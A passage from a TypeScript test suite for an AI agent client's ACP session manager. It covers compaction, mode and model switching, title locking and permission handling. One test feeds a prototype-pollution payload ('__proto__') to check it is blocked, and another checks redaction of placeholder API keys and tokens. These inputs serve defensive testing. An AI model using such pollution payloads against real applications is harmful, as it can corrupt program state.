const seen = { argv: process.argv.slice(2), geminiHome: process.env.GEMINI_HOME, harness: process.env.ANTIGRAVITY_HARNESS_PATH, requests: [] };
const rl = readline.createInterface({ input: process.stdin, crlfDelay: Infinity });
rl.on("line", (line) => {
  if (!line.trim()) return;
  const msg = JSON.parse(line);
  seen.requests.push({ method: msg.method, params: msg.params });
  if (msg.method === "initialize") {
    process.stdout.write(JSON.stringify({
      jsonrpc: "2.0",
      id: msg.id,
      result: { protocolVersion: 1, agentInfo: { name: "antigravity-acp", version: "1.4.5" } },
    }) + "\\n");
    return;
  }
  if (msg.method === "authenticate") {
    process.stdout.write(JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: {} }) + "\\n");
    return;
  }
  if (msg.method === "session/new") {
    process.stdout.write(JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: { sessionId: "s-managed-1" } }) + "\\n");
    return;
  }
  if (msg.method === "session/prompt") {
    fs.writeFileSync(${JSON.stringify(capturedPath)}, JSON.stringify(seen));
    process.stdout.write(JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: { stopReason: "end_turn" } }) + "\\n");
  }
});
`,
      { mode: 0o755 },
    );

    const ws = path.join(testCtx.dir, "ws");
    fs.mkdirSync(ws, { recursive: true });
    const thread = testCtx.db.createThread({
      projectId: null,
      title: "managed e2e",
      cwd: ws,
      engine: "agy",
    });

    const res = await testCtx.manager.sendMessage({
      threadId: thread.id,
      text: "hello managed runtime",
      mode: "auto",
    });
    assert.equal(res.disposition, "started");

    const deadline = Date.now() + 5_000;
    while (!fs.existsSync(capturedPath) && Date.now() < deadline) {
      await new Promise((r) => setTimeout(r, 25));
    }
    assert.ok(fs.existsSync(capturedPath), "应启动托管版 agy_acp_server.par 并完成 prompt");

    const seen = JSON.parse(fs.readFileSync(capturedPath, "utf8")) as {
      argv: string[];
      geminiHome: string;
      harness: string;
      requests: Array<{ method: string; params: Record<string, unknown> }>;
    };
    if (process.platform === "linux") {
      assert.deepEqual(seen.argv, ["--uid="]);
    }
    assert.equal(seen.geminiHome, testCtx.manager.managedRuntime.profileDir);
    assert.equal(seen.harness, fakeHarness);

    const methods = seen.requests.map((r) => r.method);
    assert.deepEqual(methods, ["initialize", "authenticate", "session/new", "session/prompt"]);
    assert.deepEqual((seen.requests[0]!.params.clientInfo as Record<string, unknown>), {
      name: "zed",
      version: "0.0.0",
    });
    assert.deepEqual(seen.requests[1]!.params, { methodId: "oauth-personal" });
    const meta = seen.requests[2]!.params._meta as {
      antigravity?: { disabledTools?: string[]; systemPrompt?: { append?: string } };
    };
    assert.deepEqual(meta?.antigravity?.disabledTools, ["run_workflow"]);
    assert.ok(meta?.antigravity?.systemPrompt?.append);
  } finally {
    testCtx.manager.shutdown();
    await removeTempDirAsync(testCtx.dir);
  }
});

test("AgySessionManager 消费 ACP compaction_update/compaction_summary_chunk 并支持托管版摘要历史压缩", async () => {
  const { manager, db, dir, cleanup } = makeTestManager();
  try {
    const thread = db.createThread({
      projectId: null,
      title: "compaction compat",
      cwd: dir,
      engine: "agy",
    });

    // 1. ACP 自动压缩通知：started -> summary_chunk -> completed
    const internals = manager as unknown as {
      sessions: Map<string, Record<string, unknown>>;
      onNotification(session: Record<string, unknown>, method: string, params: unknown): void;
    };
    const session: Record<string, unknown> = {
      threadId: thread.id,
      channelId: "agy",
      proc: { isClosed: false, notify() {}, kill() {} },
      sessionId: "s-compact-1",
      cwd: dir,
      accountId: null,
      homePath: null,
      profileDir: null,
      modelId: null,
      lastActivityAt: Date.now(),
      activeTurn: null,
      models: [],
      promptCapabilities: DEFAULT_ACP_PROMPT_CAPABILITIES,
      configOptions: [],
      availableModes: [],
      currentModeId: null,
      sandboxAvailableAtStart: isAgySandboxAvailable(),
      permission: "follow",
      settledExternally: false,
      streamFlushTimer: null,
      queue: [],
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
    };
    internals.sessions.set(thread.id, session);

    // 预置上下文统计与累计用量，校验 compaction_update 完成后即时复位进度环且保留累计用量
    db.setContextStats(thread.id, {
      ...db.getContextStats(thread.id),
      contextTokens: 412_000,
      contextWindow: 512_000,
      contextPercent: 80.5,
      totalInputTokens: 900_000,
      totalOutputTokens: 45_000,
    });

    internals.onNotification(session, "session/update", {
      sessionId: "s-compact-1",
      update: { sessionUpdate: "compaction_update", status: "started" },
    });
    assert.equal(db.getThreadSummary(thread.id)?.isCompacting, true);

    internals.onNotification(session, "session/update", {
      sessionId: "s-compact-1",
      update: { sessionUpdate: "compaction_summary_chunk", content: { type: "text", text: "保留了核心重构结论" } },
    });
    internals.onNotification(session, "session/update", {
      sessionId: "s-compact-1",
      update: {
        sessionUpdate: "compaction_update",
        status: "completed",
        tokensBefore: 120000,
        tokensAfter: 18000,
      },
    });
    assert.equal(db.getThreadSummary(thread.id)?.isCompacting, false);
    const statsAfterExplicit = db.getContextStats(thread.id);
    assert.equal(statsAfterExplicit.contextTokens, 18_000);
    assert.equal(statsAfterExplicit.contextWindow, 512_000);
    assert.equal(statsAfterExplicit.totalInputTokens, 900_000);
    assert.ok(statsAfterExplicit.contextPercent < 4);
    const afterAuto = db.listMessages(thread.id);
    assert.equal(afterAuto.length, 1);
    assert.equal(afterAuto[0]?.role, "system");
    assert.match(afterAuto[0]?.text ?? "", /上下文已自动压缩/);
    assert.match(afterAuto[0]?.text ?? "", /保留了核心重构结论/);

    // 1b. payload 未带 tokensBefore/tokensAfter 时，自动兜底采用当前 contextTokens 并把进度环即时归零
    db.setContextStats(thread.id, {
      ...db.getContextStats(thread.id),
      contextTokens: 428_000,
      contextWindow: 512_000,
      contextPercent: 83.6,
      totalInputTokens: 1_200_000,
    });
    internals.onNotification(session, "session/update", {
      sessionId: "s-compact-1",
      update: { sessionUpdate: "compaction_update", status: "started" },
    });
    internals.onNotification(session, "session/update", {
      sessionId: "s-compact-1",
      update: { sessionUpdate: "compaction_update", status: "completed" },
    });
    const statsAfterFallback = db.getContextStats(thread.id);
    assert.equal(statsAfterFallback.contextTokens, 0);
    assert.equal(statsAfterFallback.contextPercent, 0);
    assert.equal(statsAfterFallback.contextWindow, 512_000);
    assert.equal(statsAfterFallback.totalInputTokens, 1_200_000);
    const msgsAfterFallback = db.listMessages(thread.id);
    assert.match(msgsAfterFallback[msgsAfterFallback.length - 1]?.text ?? "", /压缩前 428,000 tokens/);

    // 2a. 托管版手动 compactThread：优先走 ACP 原地原生 /compact，保留 agySessionId 与热态进程
    const mkCompactProc = (failPrompt: boolean, prompts: string[]) => ({
      isClosed: false,
      notify() {},
      kill() {
        this.isClosed = true;
      },
      request(method: string, params?: { prompt?: Array<{ text?: string }> }) {
        if (method === "session/prompt") {
          const text = params?.prompt?.[0]?.text ?? "";
          prompts.push(text);
          return failPrompt ? Promise.reject(new Error("Method not found")) : Promise.resolve({ stopReason: "end_turn" });
        }
        return Promise.resolve({});
      },
    });
    const mkManagedFor = (t: { id: string; cwd: string; channelId?: string | null }, sessionId: string, proc: unknown) => ({
      threadId: t.id,
      channelId: t.channelId ?? "agy",
      proc,
      sessionId,
      cwd: t.cwd,
      accountId: null,
      modelId: "gemini-4-neon",
      lastActivityAt: Date.now(),
      activeTurn: null,
      inFlightPrompts: new Set(),
      models: [],
      promptCapabilities: DEFAULT_ACP_PROMPT_CAPABILITIES,
      configOptions: [],
      availableModes: [],
      currentModeId: "default",
      sandboxAvailableAtStart: isAgySandboxAvailable(),
      permission: "follow",
      settledExternally: false,
      streamFlushTimer: null,
      queue: [],
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
    });
    const appendTurnPair = (threadId: string) => {
      db.appendMessage({
        id: `${threadId}-m1`,
        threadId,
        role: "user",
        text: "请帮我重构 ACP 层",
        thinking: null,
        toolCalls: [],
        attachments: [],
        usage: null,
        createdAt: new Date().toISOString(),
      });
      db.appendMessage({
        id: `${threadId}-m2`,
        threadId,
        role: "assistant",
        text: "已完成协议抽离与单测验证",
        thinking: null,
        toolCalls: [],
        attachments: [],
        usage: null,
        createdAt: new Date().toISOString(),
      });
    };

    const nativeThread = db.createThread({ projectId: null, title: "原生压缩", cwd: thread.cwd, engine: "agy" });
    db.updateThread(nativeThread.id, { agySessionId: "s-native-acp" });
    appendTurnPair(nativeThread.id);
    const nativePrompts: string[] = [];
    internals.sessions.set(nativeThread.id, mkManagedFor(nativeThread, "s-native-acp", mkCompactProc(false, nativePrompts)));

    const nativeCompactRes = await manager.compactThread(nativeThread.id, {
      customInstructions: "保留迁移决策",
      buildSummarySeed: () => "SHOULD_NOT_BE_USED",
    });
    assert.equal(nativeCompactRes.mode, "native");
    assert.deepEqual(nativePrompts, ["/compact 保留迁移决策"]);
    assert.equal(db.getThreadSummary(nativeThread.id)?.agySessionId, "s-native-acp");
    assert.equal(db.getThreadSummary(nativeThread.id)?.isCompacting, false);
    assert.equal(db.getContextSeed(nativeThread.id), null);
    assert.ok(internals.sessions.has(nativeThread.id), "ACP 原生压缩后热态会话继续保留");
    assert.match(
      db.listMessages(nativeThread.id).at(-1)?.text ?? "",
      /Antigravity 原生历史压缩/,
    );
    internals.sessions.delete(nativeThread.id);

    // 2b. ACP 原生 /compact 失败时安全回落应用侧摘要压缩（agySessionId 置空、contextSeed 写入摘要）
    const fbThread = db.createThread({ projectId: null, title: "回落摘要", cwd: thread.cwd, engine: "agy" });
    db.updateThread(fbThread.id, { agySessionId: "s-fb-acp", contextSeed: "OLD_SEED" });
    appendTurnPair(fbThread.id);
    const fbPrompts: string[] = [];
    internals.sessions.set(fbThread.id, mkManagedFor(fbThread, "s-fb-acp", mkCompactProc(true, fbPrompts)));

    const fbRes = await manager.compactThread(fbThread.id, {
      buildSummarySeed: (msgs) => `SUMMARY(${msgs.length}): ${msgs.map((m) => m.text).join(" | ")}`,
    });
    assert.deepEqual(fbPrompts, ["/compact"]);
    assert.equal(fbRes.mode, "summary");
    assert.equal(db.getThreadSummary(fbThread.id)?.isCompacting, false);
    assert.equal(db.getThreadSummary(fbThread.id)?.agySessionId, null);
    assert.match(db.getContextSeed(fbThread.id) ?? "", /SUMMARY\(2\)/);
    assert.match(db.listMessages(fbThread.id).at(-1)?.text ?? "", /已浓缩 2 条历史消息/);

    // 3. clearThreadContext 必须清除残留 contextSeed
    await manager.clearThreadContext(thread.id);
    assert.equal(db.getContextSeed(thread.id), null);

    // 4. 压缩进行中禁止并发 sendMessage，且子进程意外退出必须复位 isCompacting=false
    internals.sessions.set(thread.id, session);
    internals.onNotification(session, "session/update", {
      sessionId: "s-compact-1",
      update: { sessionUpdate: "compaction_update", status: "started" },
    });
    assert.equal(db.getThreadSummary(thread.id)?.isCompacting, true);
    await assert.rejects(
      () => manager.sendMessage({ threadId: thread.id, text: "hello during compact", mode: "auto" }),
      /正在压缩历史上下文/,
    );
    (internals as unknown as { onProcessExit(s: Record<string, unknown>, reason: string): void }).onProcessExit(
      session,
      "crashed during compaction",
    );
    assert.equal(db.getThreadSummary(thread.id)?.isCompacting, false);
  } finally {
    cleanup();
  }
});

test("sanitizeAcpStderrExcerpt 脱敏 JSON 凭据字段与 API Key 环境变量", () => {
  const sample = `GEMINI_API_KEY=AIzaSecretValue123456789012345 {"refresh_token":"1//secret-refresh","access_token":"tok_abc"}`;
  const redacted = sanitizeAcpStderrExcerpt(sample);
  assert.doesNotMatch(redacted, /AIzaSecretValue/);
  assert.doesNotMatch(redacted, /secret-refresh/);
  assert.doesNotMatch(redacted, /tok_abc/);
});

test("AgySessionManager 托管版 isAvailable、分组模型 ACP 探针与托管目录遥测路径", async () => {
  const { manager, dir, cleanup } = makeTestManager();
  try {
    assert.equal(manager.isAvailable(), false);

    const binDir = path.join(dir, "antigravity", "runtime", "1.4.5");
    fs.mkdirSync(binDir, { recursive: true });
    const fakeServer = path.join(
      binDir,
      process.platform === "win32" ? "agy_acp_server.cmd" : "agy_acp_server.par",
    );
    const fakeScript = path.join(binDir, "probe-server.mjs");
    const fakeHarness = path.join(
      binDir,
      process.platform === "win32" ? "localharness_external.exe" : "localharness_external",
    );
    fs.writeFileSync(fakeHarness, "#!/bin/sh\nexit 0\n", { mode: 0o755 });
    writeFakeNodeWrapper(fakeServer, fakeScript);
    if (process.platform === "win32") {
      fs.writeFileSync(
        path.join(dir, "antigravity", "runtime", "active.json"),
        JSON.stringify({ version: "1.4.5", executableName: "agy_acp_server.cmd" }),
      );
    }
    const probeSid = "12345678-1234-4123-8123-1234567890ab";
    fs.writeFileSync(
      fakeScript,
      `import fs from "node:fs";
import path from "node:path";
import readline from "node:readline";
const rl = readline.createInterface({ input: process.stdin, crlfDelay: Infinity });
rl.on("line", (line) => {
  if (!line.trim()) return;
  const msg = JSON.parse(line);
  if (msg.method === "initialize") {
    process.stdout.write(JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: { protocolVersion: 1, agentInfo: { name: "antigravity-acp", version: "1.4.5" } } }) + "\\n");
  } else if (msg.method === "authenticate") {
    process.stdout.write(JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: {} }) + "\\n");
  } else if (msg.method === "session/new") {
    const convDir = path.join(process.env.GEMINI_HOME, "antigravity-acp", "conversations");
    fs.mkdirSync(convDir, { recursive: true });
    fs.writeFileSync(path.join(convDir, "${probeSid}.db"), "fake");
    fs.writeFileSync(path.join(convDir, "${probeSid}.meta"), JSON.stringify({ cwd: msg.params.cwd }));
    process.stdout.write(JSON.stringify({
      jsonrpc: "2.0",
      id: msg.id,
      result: {
        sessionId: "${probeSid}",
        configOptions: [
          {
            id: "model",
            category: "model",
            currentValue: "gemini-4-neon",
            options: [
              { group: "Google", options: [{ value: "gemini-4-neon", name: "Gemini 4 Neon" }] },
              { group: "Anthropic", options: [{ value: "claude-sonnet-5", name: "Claude Sonnet 5" }] },
            ],
          },
          {
            id: "thought_level",
            category: "thought_level",
            currentValue: "high",
            options: [{ value: "low" }, { value: "high" }],
          },
        ],
      },
    }) + "\\n");
  } else if (msg.method === "session/set_config_option") {
    const val = msg.params?.value;
    const thoughtOpts = val === "claude-sonnet-5" ? [{ value: "medium" }, { value: "max" }] : [{ value: "low" }, { value: "high" }];
    process.stdout.write(JSON.stringify({
      jsonrpc: "2.0",
      id: msg.id,
      result: {
        configOptions: [
          { id: "model", category: "model", currentValue: val },
          { id: "thought_level", category: "thought_level", currentValue: thoughtOpts[0].value, options: thoughtOpts },
        ],
      },
    }) + "\\n");
  } else if (msg.method === "session/close") {
    process.stdout.write(JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: {} }) + "\\n");
  }
});
`,
      { mode: 0o755 },
    );

    await manager.managedRuntime.updateConfig({ authMethod: "gemini-api-key", apiKey: "AIza-probe-key" });
    assert.equal(manager.isAvailable(), true);

    const models = await manager.listModels(true);
    assert.deepEqual(
      models.map((m) => [m.modelId, m.name]),
      [
        ["gemini-4-neon", "Gemini 4 Neon"],
        ["claude-sonnet-5", "Claude Sonnet 5"],
      ],
    );
    // 一次性探针会话的 .db / .meta 必须已被自动清理
    const probeDb = path.join(manager.managedRuntime.acpDir, "conversations", `${probeSid}.db`);
    assert.equal(fs.existsSync(probeDb), false);
  } finally {
    manager.shutdown();
    await removeTempDirAsync(dir);
  }
});

test("config_option_update 校验思考档位并更新分组模型缓存，current_mode_update 不落库 plan", () => {
  const { manager, db, dir, cleanup } = makeTestManager();
  try {
    const thread = db.createThread({
      projectId: null,
      title: "update-guard",
      cwd: dir,
      engine: "agy",
    });
    const internals = manager as unknown as {
      sessions: Map<string, Record<string, unknown>>;
      onNotification(session: Record<string, unknown>, method: string, params: unknown): void;
    };
    const session: Record<string, unknown> = {
      threadId: thread.id,
      channelId: "agy",
      proc: { isClosed: false, notify() {}, kill() {} },
      sessionId: "s-guard-1",
      cwd: dir,
      accountId: null,
      homePath: null,
      profileDir: null,
      modelId: null,
      lastActivityAt: Date.now(),
      activeTurn: null,
      models: [],
      promptCapabilities: DEFAULT_ACP_PROMPT_CAPABILITIES,
      configOptions: [],
      availableModes: [],
      currentModeId: null,
      sandboxAvailableAtStart: isAgySandboxAvailable(),
      permission: "follow",
      settledExternally: false,
      streamFlushTimer: null,
      queue: [],
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
    };
    internals.sessions.set(thread.id, session);

    internals.onNotification(session, "session/update", {
      sessionId: "s-guard-1",
      update: {
        sessionUpdate: "config_option_update",
        configOptions: [
          {
            id: "model",
            currentValue: "gemini-4-neon",
            options: [{ group: "G", options: [{ value: "gemini-4-neon", name: "Gemini 4" }] }],
          },
          {
            id: "thought_level",
            category: "thought_level",
            currentValue: "not-a-valid-level",
            options: [{ value: "low" }, { value: "high" }],
          },
        ],
      },
    });
    assert.equal(db.getThreadSummary(thread.id)?.modelId, "gemini-4-neon");
    assert.notEqual(db.getThreadSummary(thread.id)?.thinkingLevel, "not-a-valid-level");
    assert.deepEqual(manager.getAvailableThinkingLevels(thread.id), ["low", "high"]);

    internals.onNotification(session, "session/update", {
      sessionId: "s-guard-1",
      update: { sessionUpdate: "current_mode_update", currentModeId: "plan" },
    });
    assert.equal(db.getThreadSummary(thread.id)?.agyMode, null);

    internals.onNotification(session, "session/update", {
      sessionId: "s-guard-1",
      update: { sessionUpdate: "current_mode_update", currentModeId: "auto_edit" },
    });
    assert.equal(db.getThreadSummary(thread.id)?.agyMode, "auto_edit");
  } finally {
    cleanup();
  }
});

test("stopReason=cancelled/error 与失败回合清空队列，且 session/request_permission 合并 toolRawMeta", async () => {
  const { manager, db, cleanup } = makeTestManager();
  try {
    const thread = db.createThread({
      projectId: null,
      title: "ACP 边界回归",
      cwd: "/tmp/keycode",
      engine: "agy",
    });
    let resolvePrompt!: (value: unknown) => void;
    const fakeProc = {
      isClosed: false,
      notify() {},
      kill() {},
      request() {
        return new Promise((resolve) => {
          resolvePrompt = resolve;
        });
      },
    };
    const internals = manager as unknown as {
      sessions: Map<string, Record<string, unknown>>;
      startTurn(s: Record<string, unknown>, input: { text: string; images: [] }): void;
      onNotification(s: Record<string, unknown>, method: string, params: unknown): void;
      onAgentRequest(s: Record<string, unknown>, method: string, params: unknown): Promise<unknown>;
    };
    const session: Record<string, unknown> = {
      threadId: thread.id,
      channelId: "agy",
      proc: fakeProc,
      sessionId: "s-edge-1",
      cwd: "/tmp/keycode",
      accountId: null,
      modelId: "gemini-4-neon",
      lastActivityAt: Date.now(),
      activeTurn: null,
      models: [],
      promptCapabilities: DEFAULT_ACP_PROMPT_CAPABILITIES,
      configOptions: [],
      availableModes: [],
      currentModeId: "accept-edits",
      sandboxAvailableAtStart: true,
      permission: "follow",
      settledExternally: false,
      streamFlushTimer: null,
      queue: [{ text: "排队消息不应被失败吞掉后继续跑" }],
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
    };
    internals.sessions.set(thread.id, session);

    // 1. startTurn 启动后，tool_call 带 kind=edit，但随后的 request_permission 省略 kind -> 合并后应自动放行
    internals.startTurn(session, { text: "测试", images: [] });
    internals.onNotification(session, "session/update", {
      sessionId: "s-edge-1",
      update: {
        sessionUpdate: "tool_call",
        toolCallId: "tc-edit-1",
        name: "edit_file",
        kind: "edit",
        status: "pending",
        rawInput: { Path: "/tmp/keycode/a.ts" },
      },
    });
    const permRes = await internals.onAgentRequest(session, "session/request_permission", {
      toolCall: { toolCallId: "tc-edit-1" },
      options: [{ optionId: "allow-once", name: "Allow", kind: "allow_once" }],
    });
    assert.deepEqual(permRes, { outcome: { outcome: "selected", optionId: "allow-once" } });

    // 2. elicitation mode=url 应立即 decline；v1 session/elicitation 应嵌套返回
    const urlDecline = await internals.onAgentRequest(session, "elicitation/create", {
      mode: "url",
      message: "Open browser",
    });
    assert.deepEqual(urlDecline, { action: "decline" });
    const v1UrlDecline = await internals.onAgentRequest(session, "session/elicitation", {
      mode: "url",
      message: "Open browser",
    });
    assert.deepEqual(v1UrlDecline, { action: { action: "decline" } });

    // 3. stopReason=cancelled 标为 interrupted 且清空排队，不把下一条消息发出
    resolvePrompt({ stopReason: "cancelled" });
    await Promise.resolve();
    await Promise.resolve();
    assert.equal(db.getThreadSummary(thread.id)?.status, "interrupted");
    assert.equal((session.queue as unknown[]).length, 0);
    assert.equal(session.activeTurn, null);

    // 4. extractAgyTaskMetadata 识别标题式调用与批量 Subagents[]，并忽略 MCP 工具
    const titleSub = extractAgyTaskMetadata({
      title: "Running invoke_subagent",
      kind: "other",
      rawInput: { Subagents: [{ Role: "Auditor", Prompt: "Check" }, { Role: "Tester", Prompt: "Test" }] },
    });
    assert.equal(titleSub?.taskKind, "subagent");
    assert.equal(titleSub?.taskLabel, "Auditor, Tester");
    const mcpIgnored = extractAgyTaskMetadata({
      name: "invoke_subagent",
      _meta: { is_mcp_tool_call: true },
      rawInput: { Role: "Fake" },
    });
    assert.equal(mcpIgnored, null);

    // 5. buildElicitationAcceptContent 防原型污染并截断整数
    const parsedForm = parseElicitationRequest({
      requestedSchema: {
        properties: {
          count: { type: "integer", title: "数量" },
        },
      },
    });
    const accepted = buildElicitationAcceptContent(
      parsedForm.fields,
      parsedForm.numericFieldIds,
      '{"count":3.9,"__proto__":{"polluted":true},"extra":"ok"}',
      true,
      { integerFieldIds: parsedForm.integerFieldIds, arrayBounds: parsedForm.arrayBounds },
    );
    assert.equal(accepted.count, 3);
    assert.equal(accepted.extra, "ok");
    assert.equal(({} as Record<string, unknown>).polluted, undefined);
  } finally {
    cleanup();
  }
});

test("DEFAULT_AGY_SLASH_COMMANDS 包含 /usage 且 normalizeAgyAvailableCommands 将核心指令置顶并本地化描述", () => {
  assert.ok(DEFAULT_AGY_SLASH_COMMANDS.some((c) => c.name === "usage"));
  assert.equal(DEFAULT_AGY_SLASH_COMMANDS[0]?.name, "usage");

  const normalized = normalizeAgyAvailableCommands([
    { name: "a11y-debugging", description: "a11y helper" },
    { name: "goal", description: "Run goal" },
    { name: "compact", description: "Compact" },
    { name: "/usage", description: "Show session token usage and account quota" },
    { name: "plan", description: "Plan" },
    { name: "usage", description: "duplicate" },
  ]);
  assert.deepEqual(
    normalized.map((c) => c.name),
    ["usage", "default", "accept-edits", "compact", "goal", "a11y-debugging"],
  );
  assert.equal(normalized.some((c) => c.name === "plan"), false, "plan 不应出现在斜杠命令推荐里造成假切模式");
  assert.equal(normalized[0]?.description, "查看当前会话上下文、累计 Token 与账号实时额度");
});

test("sendMessage 斜杠模式命令映射：/plan 给提示不发模型，/default 与 /accept-edits 走真实 set_mode", async () => {
  const { manager, db, cleanup } = makeTestManager();
  try {
    const internals = manager as unknown as { sessions: Map<string, Record<string, unknown>> };
    const t = db.createThread({ projectId: null, title: "模式斜杠", cwd: "/tmp/keycode", engine: "agy" });

    // 1. /plan 返回 system 提示，不拉起会话、不消耗模型
    const hint = await manager.sendMessage({ threadId: t.id, text: "/plan", mode: "auto" });
    assert.equal(hint.disposition, "mode_hint");
    assert.equal(hint.message.role, "system");
    assert.match(hint.message.text, /模式选择器/);
    assert.equal(internals.sessions.size, 0);
    assert.equal(db.listMessages(t.id).length, 1);

    // 2. /accept-edits 与 /default 走真实 session/set_mode 且零 session/prompt
    const setModes: string[] = [];
    const prompts: string[] = [];
    const proc = {
      isClosed: false,
      notify() {},
      kill() {
        proc.isClosed = true;
      },
      request(method: string, params?: { modeId?: string; prompt?: Array<{ text?: string }> }) {
        if (method === "session/set_mode" && params?.modeId) setModes.push(params.modeId);
        if (method === "session/prompt") prompts.push(params?.prompt?.[0]?.text ?? "");
        return Promise.resolve({});
      },
    };
    const session: Record<string, unknown> = {
      threadId: t.id,
      channelId: t.channelId ?? "agy",
      proc,
      sessionId: "s-mode-slash",
      cwd: t.cwd,
      accountId: null,
      modelId: "gemini-4-neon",
      lastActivityAt: Date.now(),
      activeTurn: null,
      inFlightPrompts: new Set(),
      models: [],
      promptCapabilities: DEFAULT_ACP_PROMPT_CAPABILITIES,
      configOptions: [],
      availableModes: [
        { id: "default", name: "Default" },
        { id: "accept-edits", name: "Accept edits" },
      ],
      currentModeId: "default",
      sandboxAvailableAtStart: isAgySandboxAvailable(),
      permission: "ask",
      settledExternally: false,
      streamFlushTimer: null,
      queue: [],
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
    };
    internals.sessions.set(t.id, session);
    db.updateThread(t.id, { agySessionId: "s-mode-slash" });

    const r1 = await manager.sendMessage({ threadId: t.id, text: "  /accept-edits  ", mode: "auto" });
    assert.equal(r1.disposition, "mode_changed");
    assert.deepEqual(setModes, ["accept-edits"]);
    assert.equal(db.getThreadSummary(t.id)?.agyMode, "accept-edits");
    assert.equal(db.getThreadSummary(t.id)?.agyPermission, "follow");

    const r2 = await manager.sendMessage({ threadId: t.id, text: "/default", mode: "auto" });
    assert.equal(r2.disposition, "mode_changed");
    assert.deepEqual(setModes, ["accept-edits", "default"]);
    assert.equal(db.getThreadSummary(t.id)?.agyMode, "default");
    assert.equal(db.getThreadSummary(t.id)?.agyPermission, "ask");
    assert.deepEqual(prompts, [], "模式斜杠绝不发送 session/prompt");

    // 3. 运行中切模式被拒绝
    session.activeTurn = { promptCompleted: false };
    await assert.rejects(
      () => manager.sendMessage({ threadId: t.id, text: "/default", mode: "auto" }),
      /正在运行/,
    );
  } finally {
    cleanup();
  }
});

test("模型目录以 configOptions 为准且 updateModel 自动拆解旧式 -high/-xhigh 后缀", async () => {
  const { manager, db, cleanup } = makeTestManager();
  try {
    const internals = manager as unknown as {
      sessions: Map<string, Record<string, unknown>>;
      applySessionSetup: (s: Record<string, unknown>, result: unknown) => void;
    };
    const t = db.createThread({ projectId: null, title: "模型后缀拆解", cwd: "/tmp/keycode", engine: "agy" });
    const baseConfig = [
      {
        id: "model",
        category: "model",
        currentValue: "gemini-4-neon",
        options: [
          { value: "gemini-4-neon", name: "Gemini Neon" },
          { value: "gemini-4-carbon", name: "Gemini Carbon" },
        ],
      },
      {
        id: "thought_level",
        category: "thought_level",
        currentValue: "low",
        options: [
          { value: "low", name: "Low" },
          { value: "medium", name: "Medium" },
          { value: "high", name: "High" },
          { value: "xhigh", name: "Extra" },
        ],
      },
    ];
    const cfgCalls: Array<{ configId: string; value: string }> = [];
    const proc = {
      isClosed: false,
      notify() {},
      kill() {
        proc.isClosed = true;
      },
      request(method: string, params?: { configId?: string; value?: string }) {
        if (method === "session/set_config_option" && params?.configId && params.value) {
          cfgCalls.push({ configId: params.configId, value: params.value });
          const opts = session.configOptions as Array<{ id: string; currentValue: string }>;
          const opt = opts.find((o) => o.id === params.configId);
          if (opt) opt.currentValue = params.value;
          return Promise.resolve({ configOptions: session.configOptions });
        }
        return Promise.resolve({});
      },
    };
    const session: Record<string, unknown> = {
      threadId: t.id,
      channelId: t.channelId ?? "agy",
      proc,
      sessionId: "s-model-test",
      cwd: t.cwd,
      accountId: null,
      modelId: "gemini-4-neon",
      lastActivityAt: Date.now(),
      activeTurn: null,
      inFlightPrompts: new Set(),
      models: [],
      promptCapabilities: DEFAULT_ACP_PROMPT_CAPABILITIES,
      configOptions: structuredClone(baseConfig),
      availableModes: [],
      currentModeId: "default",
      sandboxAvailableAtStart: isAgySandboxAvailable(),
      permission: "ask",
      settledExternally: false,
      streamFlushTimer: null,
      queue: [],
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
    };
    internals.applySessionSetup(session, {
      sessionId: "s-model-test",
      models: {
        currentModelId: "gemini-4-neon",
        availableModels: [
          { modelId: "gemini-4-neon-high", name: "Gemini Neon (High)" },
          { modelId: "gemini-4-neon-xhigh", name: "Gemini Neon (XHigh)" },
          { modelId: "gemini-4-carbon", name: "Gemini Carbon" },
        ],
      },
      configOptions: session.configOptions,
      modes: { currentModeId: "default", availableModes: [] },
    });
    assert.deepEqual(
      (session.models as Array<{ modelId: string }>).map((m) => m.modelId),
      ["gemini-4-neon", "gemini-4-carbon"],
      "managed.models 应以 configOptions 的权威模型列表为准",
    );

    internals.sessions.set(t.id, session);
    await manager.updateModel(t.id, "gemini-4-carbon-xhigh");
    assert.deepEqual(cfgCalls, [
      { configId: "model", value: "gemini-4-carbon" },
      { configId: "thought_level", value: "xhigh" },
    ]);
    assert.equal(db.getThreadSummary(t.id)?.modelId, "gemini-4-carbon");
    assert.equal(db.getThreadSummary(t.id)?.thinkingLevel, "xhigh");
  } finally {
    cleanup();
  }
});

test("session_info_update 采纳原生自动标题但绝不覆盖手动改名（titleLocked）", async () => {
  const { manager, db, cleanup } = makeTestManager();
  try {
    const internals = manager as unknown as {
      sessions: Map<string, Record<string, unknown>>;
      onNotification: (s: Record<string, unknown>, method: string, params: unknown) => void;
    };
    const t = db.createThread({ projectId: null, title: "首句截断的临时标题", cwd: "/tmp/keycode", engine: "agy" });
    assert.equal(db.isThreadTitleLocked(t.id), false);
    const session = {
      threadId: t.id,
      sessionId: "s-title-native",
      proc: { isClosed: false, notify() {}, request: () => Promise.resolve({}), kill() {} },
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
      queue: [],
      notify() {},
      kill() {},
      activeTurn: null,
      lastActivityAt: Date.now(),
    };
    internals.sessions.set(t.id, session);

    internals.onNotification(session, "session/update", {
      sessionId: "s-title-native",
      update: { sessionUpdate: "session_info_update", title: "重构 ACP 权限队列" },
    });
    assert.equal(db.getThreadSummary(t.id)?.title, "重构 ACP 权限队列");

    // 用户手动改名上锁后，后续自动标题不再覆盖
    db.updateThread(t.id, { title: "手动锁定的名字", titleLocked: true });
    assert.equal(db.isThreadTitleLocked(t.id), true);
    internals.onNotification(session, "session/update", {
      sessionId: "s-title-native",
      update: { sessionUpdate: "session_info_update", title: "后来的自动标题" },
    });
    assert.equal(db.getThreadSummary(t.id)?.title, "手动锁定的名字");
  } finally {
    cleanup();
  }
});

test("elicitation 含无法渲染的必填字段时立即 decline 且不生成卡片；卡死线 16 分钟不误杀 11 分钟静默", async () => {
  const { manager, db, cleanup } = makeTestManager();
  try {
